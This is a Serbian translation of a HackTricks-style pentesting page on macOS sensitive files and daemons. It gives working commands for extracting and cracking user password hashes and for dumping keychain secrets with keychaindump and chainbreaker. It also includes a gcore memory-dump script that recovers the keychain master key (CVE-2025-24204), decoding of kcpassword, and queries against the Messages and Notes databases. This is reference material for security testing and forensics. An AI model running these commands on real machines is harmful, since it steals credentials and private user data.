# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>macOS: osetljive lokacije i zanimljivi demoni

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>Lozinke

### <span class="translation-source-anchor" id="shadow-passwords"></span>Senčene lozinke

Senčena lozinka se čuva u konfiguraciji korisnika u plist datotekama koje se nalaze u **`/var/db/dslocal/nodes/Default/users/`**.\
Sledeća jednolinijska komanda može se koristiti za ispis **svih informacija o korisnicima** (uključujući podatke o hešu):

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**Skripte poput ove**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2) ili [**ove**](https://github.com/octomagon/davegrohl.git) mogu se koristiti za transformisanje heša u **hashcat** **format**.

Alternativna jednolinijska komanda ispisuje akreditive svih naloga koji nisu servisni u hashcat formatu `-m 7100` (macOS PBKDF2-SHA512):

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

Još jedan način da se dobije `ShadowHashData` korisnika jeste pomoću `dscl`: `` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>Konvertovanje kopiranog ShadowHashData na Linuxu

Ako je atribut kopiran na Linux računar za razbijanje lozinki, sačuvajte **samo njegove heksadecimalne bajtove** (ne i oznaku `ShadowHashData:`) u datoteku `shadowhash.hex`. Na Ubuntu-u, `libplist-utils` konvertuje dekodirani binarni plist u čitljiv XML bez macOS alata `plutil`.<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

U XML-u koristite `iterations` i base64 vrednosti za `salt` i `entropy` iz **`SALTED-SHA512-PBKDF2`**, a ne zasebni SRP verifikator. Podesite `salt_b64` i `entropy_b64` na odgovarajući sadržaj iz XML-a `<data>`. Dekodirajte ih u heksadecimalni oblik i sastavite jedan red kao `$ml$<iterations>$<salt_hex>$<entropy_hex>` za Hashcat režim `7100`. Ovo je pogađanje van mreže nakon pribavljanja heša sa privilegovanim pristupom, a ne metoda za početni pristup ili eskalaciju privilegija.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

Ova datoteka se **koristi samo** kada je sistemski ID pokrenut u **jednokorisničkom režimu** (dakle, ne baš često).

### <span class="translation-source-anchor" id="keychain-dump"></span>Ispis sadržaja ključa

Imajte na umu da će, pri korišćenju binarne datoteke security za **ispis dešifrovanih lozinki**, od korisnika biti zatraženo da odobri ovu radnju.

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

U novijim verzijama macOS-a najzanimljivije lokacije za čuvanje podataka su obično **`~/Library/Keychains/login.keychain-db`** i **`/Library/Keychains/System.keychain`**. To su datoteke zasnovane na SQLite-u, ali pristup običnom tekstu i dalje posreduje **`securityd`**: krađom sirove baze podataka uglavnom se dobijaju metapodaci i šifrovani blokovi podataka, osim ako ne pribavite i korisničku lozinku, `SystemKey` ili glavni ključ iz memorije.<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> Na osnovu ovog komentara [juuso/keychaindump#10 (comment)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760), izgleda da ovi alati više ne rade u Big Sur-u.

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Pregled alata Keychaindump

Razvijen je alat pod nazivom **keychaindump** za izdvajanje lozinki iz macOS privezaka ključeva, ali ima ograničenja u novijim verzijama macOS-a, poput Big Sur-a, kao što je navedeno u [raspravi](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760). Za upotrebu alata **keychaindump** , napadač mora da dobije pristup i eskalira privilegije do nivoa **root**. Алат користи чињеницу да је привезак кључева подразумевано откључан након пријављивања корисника, ради лакшег коришћења, што апликацијама омогућава приступ без поновног уношења корисничке лозинке. Међутим, ако корисник одлучи да закључава привезак кључева након сваке употребе, **keychaindump** постаје неефикасан.

**Keychaindump** функционише тако што циља одређени процес под називом **securityd**, који Apple описује као демон за ауторизацију и криптографске операције, неопходан за приступ привеску кључева. Процес издвајања обухвата проналажење **главног кључа** изведеног из корисничке лозинке за пријављивање. Овај кључ је неопходан за читање датотеке привеска кључева. Да би пронашао **главни кључ**, **keychaindump** скенира меморијски хип процеса **securityd** помоћу команде `vmmap`, тражећи могуће кључеве у областима означеним са `MALLOC_TINY`. За преглед ових меморијских локација користи се следећа команда:

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

Након проналажења могућих главних кључева, **keychaindump** претражује хипове у потрази за одређеним обрасцем (`0x0000000000000018`) који указује на могућег кандидата за главни кључ. Да би се овај кључ употребио, потребни су додатни кораци, укључујући уклањање обфускације, као што је наведено у изворном коду алата **keychaindump**. Аналитичари који се баве овом темом треба да имају на уму да се кључни подаци за дешифровање привеска кључева чувају у меморији процеса **securityd** . Пример команде за покретање алата **keychaindump** :

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>razbijač lanca

[**Chainbreaker**](https://github.com/n0fate/chainbreaker) може да издвоји следеће врсте информација из привеска кључева система macOS на форензички поуздан начин:

- Хеширана лозинка привеска кључева, погодна за разбијање помоћу алата [hashcat](https://hashcat.net/hashcat/) или [John the Ripper](https://www.openwall.com/john/)
- Интернет лозинке
- Опште лозинке
- Приватни кључеви
- Јавни кључеви
- X509 сертификати
- Безбедне белешке
- Appleshare лозинке

Ако су доступни лозинка за откључавање привеска кључева, главни кључ добијен помоћу алата [volafox](https://github.com/n0fate/volafox) или [volatility](https://github.com/volatilityfoundation/volatility), или датотека за откључавање као што је SystemKey, Chainbreaker ће приказати и лозинке у отвореном тексту.

Без једног од ових начина за откључавање привеска кључева, Chainbreaker ће приказати све остале доступне информације.

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**Избаци кључеве привеска кључева**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**Избаци кључеве привеска кључева (са лозинкама) помоћу алата SystemKey**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**Избаци кључеве привеска кључева (са лозинкама) разбијањем хеша**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**Избаците кључеве из привеска (са лозинкама) помоћу снимка меморије**

[Пратите ове кораке](../index.html#dumping-memory-with-osxpmem) да бисте направили **снимак меморије**

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**Избаците кључеве из привеска (са лозинкама) помоћу корисничке лозинке**

Ако знате корисничку лозинку, можете је употребити да **избаците и дешифрујете привеске који припадају том кориснику**.

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>Главни кључ привеска преко `gcore` права (CVE-2025-24204)

macOS 15.0 (Sequoia) испоручен је са `/usr/bin/gcore` и правом **`com.apple.system-task-ports.read`** , па је сваки локални администратор (или злонамерна потписана апликација) могао да избаци **меморију било ког процеса чак и уз укључен SIP/TCC**. Избацивање `securityd` открива **главни кључ привеска** у читљивом облику и омогућава дешифровање датотеке `login.keychain-db` без корисничке лозинке.<sup>[[1]](#references)</sup>

**Брза репродукција на рањивим верзијама (15.0–15.2):**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
Унесите издвојени хексадецимални кључ у Chainbreaker (`--key <hex>`) да бисте дешифровали привезак за пријаву. Apple је уклонио то право у **macOS 15.3+**, па ово функционише само на незакрпљеним верзијама Sequoia или системима на којима је остала рањива бинарна датотека.

### kcpassword

Датотека **kcpassword** садржи **корисничку лозинку за пријаву**, али само ако је власник система **омогућио аутоматско пријављивање**. Зато ће корисник бити аутоматски пријављен без захтева за унос лозинке (што није баш безбедно).

Лозинка је у датотеци **`/etc/kcpassword`** ускладиштена XOR-овањем са кључем **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`**. Ако је корисничка лозинка дужа од кључа, кључ ће се поново користити.\
Због тога је лозинку прилично лако повратити, на пример помоћу скрипти као што је [**ова**](https://gist.github.com/opshope/32f65875d45215c3677d).

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>Занимљиве информације у базама података

### <span class="translation-source-anchor" id="messages"></span>Поруке

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>Обавештења

Пре **Sequoia**, складиште Центра за обавештења обично се може пронаћи у **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`**. У систему **Sequoia+** Apple га је преместио у групни контејнер **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`** заштићен механизмом TCC.

Већина занимљивих информација смештена је у колонама **blob** , па ћете морати да издвојите тај садржај и претворите га у читљив облик (`plutil -p -`, `strings` или мали парсер). Примери брзе провере:

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>Недавни проблеми са приватношћу (база података NotificationCenter)

- У macOS-у **14.7–15.1** Apple је чувао садржај банера у SQLite бази `db2/db` без одговарајућег уклањања осетљивих података. CVE-ови **CVE-2024-44292/44293/40838/54504** омогућавали су сваком локалном кориснику да прочита текст обавештења других корисника једноставним отварањем базе (без TCC упита).<sup>[[3]](#references)</sup>
- Apple је ублажио овај проблем премештањем базе у `group.com.apple.usernoted` и њеном заштитом механизмом TCC у новијим верзијама Sequoia, па је на актуелним системима обично потребан одговарајући кориснички контекст или заобилажење механизма TCC да би се она прочитала.<sup>[[4]](#references)</sup>
- На застарелим крајњим уређајима копирајте датотеке `db`, `db-wal` и `db-shm` заједно пре ажурирања или поновног покретања ако желите да сачувате артефакте.

### <span class="translation-source-anchor" id="notes"></span>Napomene

Korisničke **beleške** mogu se pronaći u `~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

Ako je gornji jednolinijski ispis previše bučan, izvezite `ZICNOTEDATA.ZDATA`, raspakujte ga pomoću gunzip-a i obradite protobuf: to je obično pouzdanije nego direktno pokretanje komande `strings` nad SQLite bazom.

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>Pozadinski zadaci / stavke pri prijavi

Od sistema **Ventura**, stavke pri prijavi koje je odobrio korisnik i nekoliko pozadinskih zadataka evidentiraju se u **BTM** skladištima, kao što su **`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** i verzionisana sistemska keš memorija **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`**.

Ove datoteke su korisne za brzo prepoznavanje mehanizama opstanka, pomoćnih alata i nekih pozadinskih stavki kojima upravlja MDM:

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

Za informacije o mehanizmima opstanka i internoj strukturi BTM-a pogledajte [stranicu o lokacijama automatskog pokretanja](../../macos-auto-start-locations.md#login-items) i [beleške o upravljanju pozadinskim zadacima](../macos-security-protections/README.md#background-tasks-management).

## <span class="translation-source-anchor" id="preferences"></span>Podešavanja

U aplikacijama za macOS podešavanja se nalaze u **`$HOME/Library/Preferences`** , a u iOS-u se nalaze u `/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`.

U macOS-u se alatka komandne linije **`defaults`** može koristiti za **izmenu datoteke podešavanja**.

**`/usr/sbin/cfprefsd`** pruža XPC usluge `com.apple.cfprefsd.daemon` i `com.apple.cfprefsd.agent` i može se pozvati da izvrši radnje poput izmene podešavanja.

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>OpenDirectory дозволе.plist

Datoteka `/System/Library/OpenDirectory/permissions.plist` sadrži dozvole primenjene na atribute čvorova i zaštićena je mehanizmom SIP.\
Ova datoteka dodeljuje dozvole određenim korisnicima na osnovu UUID-a (a ne UID-a) kako bi mogli da pristupe određenim osetljivim informacijama, kao što su `ShadowHashData`, `HeimdalSRPKey` i `KerberosKeys`, između ostalog:

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>Sistemska obaveštenja

### <span class="translation-source-anchor" id="darwin-notifications"></span>Darwin obaveštenja

Glavni demon za obaveštenja je **`/usr/sbin/notifyd`**. Da bi primali obaveštenja, klijenti se moraju registrovati preko Mach porta `com.apple.system.notification_center` (proverite ih pomoću `sudo lsmp -p <pid notifyd>`). Demon se može konfigurisati datotekom `/etc/notify.conf`.

Nazivi obaveštenja su jedinstveni zapisi u obrnutom DNS formatu, a kada se obaveštenje pošalje na jedan od tih naziva, primiće ga klijent ili klijenti koji su naznačili da mogu da ga obrade.

Moguće je izbaciti trenutni status (i videti sve nazive) slanjem signala SIGUSR2 procesu notifyd i čitanjem generisane datoteke: `/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>Centar za distribuirana obaveštenja

**Centar za distribuirana obaveštenja** , čiji je glavni izvršni fajl **`/usr/sbin/distnoted`**, predstavlja još jedan način slanja obaveštenja. Izlaže neke XPC usluge i obavlja određene provere kako bi pokušao da verifikuje klijente.

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Apple push obaveštenja (APN)

U ovom slučaju, aplikacije mogu da se registruju za **teme**. Klijent će generisati token povezivanjem sa Apple-ovim serverima preko **`apsd`**.\
Zatim će i pružaoci usluga generisati token i moći će da se povežu sa Apple serverima kako bi slali poruke klijentima. Ove poruke će lokalno primiti **`apsd`** , koji će proslediti obaveštenje aplikaciji koja ga čeka.

Podešavanja se nalaze u `/Library/Preferences/com.apple.apsd.plist`.

U macOS-u postoji lokalna baza podataka poruka na lokaciji `/Library/Application\ Support/ApplePushService/aps.db`, a u iOS-u na lokaciji `/var/mobile/Library/ApplePushService`. Sadrži 3 tabele: `incoming_messages`, `outgoing_messages` i `channel`.

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

Informacije o demonu i vezama mogu se dobiti i pomoću:

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>Korisnička obaveštenja

To su obaveštenja koja bi korisnik trebalo da vidi na ekranu:

- **`CFUserNotification`**: Ovi API-ji omogućavaju prikazivanje iskačućeg prozora sa porukom na ekranu.
- **Tabla obaveštenja**: U iOS-u prikazuje baner koji nestaje i čuva se u Centru za obaveštenja.
- **`NSUserNotificationCenter`**: Nasleđena usluga Centra za obaveštenja u macOS-u. U starijim izdanjima baza podataka se obično nalazi u `/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`; u sistemu Sequoia i novijim izdanjima premeštena je u `~/Library/Group Containers/group.com.apple.usernoted/db2/db`.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [HelpNetSecurity – macOS gcore entitlement omogućio izdvajanje glavnog ključa Keychain-a (CVE-2025-24204)](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Apple Platform Security – Zaštita podataka u Keychain-u](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – Otkrivanje podataka SQLite baze Centra za obaveštenja (CVE-2024-44292 и др.)](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – Apple rešava pitanja privatnosti u vezi sa bazom podataka Centra za obaveštenja u macOS Sequoia](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – Razbijanje lozinki u macOS-u](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Primeri hash vrednosti za Hashcat – macOS v10.8+ (PBKDF2-SHA512)](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
